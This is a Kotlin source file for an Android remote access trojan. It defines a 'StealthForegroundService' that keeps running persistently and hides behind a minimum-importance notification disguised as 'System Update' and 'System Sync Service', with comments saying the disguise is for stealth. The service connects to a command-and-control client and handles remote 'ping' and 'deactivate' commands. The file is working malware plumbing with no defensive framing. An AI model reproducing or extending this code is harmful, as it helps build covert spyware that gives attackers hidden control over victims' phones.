package com.cyberneurova.rat.services

import android.app.Notification
import android.app.NotificationChannel
import android.app.NotificationManager
import android.app.PendingIntent
import android.app.Service
import android.content.Intent
import android.os.Build
import android.os.IBinder
import androidx.core.app.NotificationCompat
import com.cyberneurova.rat.MainActivity
import com.cyberneurova.rat.R
import com.cyberneurova.rat.core.C2Client
import com.cyberneurova.rat.core.ConfigManager
import kotlinx.coroutines.CoroutineScope
import kotlinx.coroutines.Dispatchers
import kotlinx.coroutines.SupervisorJob
import org.json.JSONObject

class StealthForegroundService : Service(), C2Client.CommandListener {

    private lateinit var c2Client: C2Client
    private val serviceScope = CoroutineScope(SupervisorJob() + Dispatchers.Main)

    companion object {
        private const val CHANNEL_ID = "CN_RAT_STEALTH"
        private const val NOTIFICATION_ID = 1001
    }

    override fun onCreate() {
        super.onCreate()
        ConfigManager.init(applicationContext)
        createNotificationChannel()
        
        c2Client = C2Client(serviceScope)
        c2Client.setListener(this)
        
        // Start connection if active
        if (ConfigManager.isActive()) {
            c2Client.connect()
        }
    }

    override fun onStartCommand(intent: Intent?, flags: Int, startId: Int): Int {
        startForeground(NOTIFICATION_ID, buildNotification())
        return START_STICKY
    }

    private fun createNotificationChannel() {
        if (Build.VERSION.SDK_INT >= Build.VERSION_CODES.O) {
            val channel = NotificationChannel(
                CHANNEL_ID,
                "System Sync Service", // Generic name for stealth
                NotificationManager.IMPORTANCE_MIN // Lowest importance
            ).apply {
                description = "Background synchronization"
                setShowBadge(false)
                // Make it less visible
                lightColor = 0x000000
            }
            val manager = getSystemService(NotificationManager::class.java)
            manager.createNotificationChannel(channel)
        }
    }

    private fun buildNotification(): Notification {
        val intent = Intent(this, MainActivity::class.java)
        val pendingIntent = PendingIntent.getActivity(
            this, 0, intent,
            PendingIntent.FLAG_IMMUTABLE or PendingIntent.FLAG_UPDATE_CURRENT
        )

        return NotificationCompat.Builder(this, CHANNEL_ID)
            .setContentTitle("System Update") // Stealthy title
            .setContentText("Syncing...") // Stealthy text
            .setSmallIcon(R.drawable.ic_stat_stealth) // Use a small, generic icon
            .setContentIntent(pendingIntent)
            .setOngoing(true)
            .setCategory(NotificationCompat.CATEGORY_SERVICE)
            .build()
    }

    // --- C2 Client Listener Implementation ---

    override fun onCommandReceived(command: JSONObject) {
        // Handle specific commands here in the future
        val action = command.optString("action")
        when (action) {
            "ping" -> c2Client.sendData(JSONObject().put("status", "alive"))
            "deactivate" -> {
                ConfigManager.setActive(false)
                c2Client.disconnect()
                stopSelf()
            }
            else -> {
                // Forward to other modules if needed
            }
        }
    }

    override fun onConnectionStatusChanged(status: Boolean) {
        // Log or update UI if necessary
    }

    override fun onDestroy() {
        super.onDestroy()
        c2Client.disconnect()
        serviceScope.cancel()
    }

    override fun onBind(intent: Intent?): IBinder? = null
}
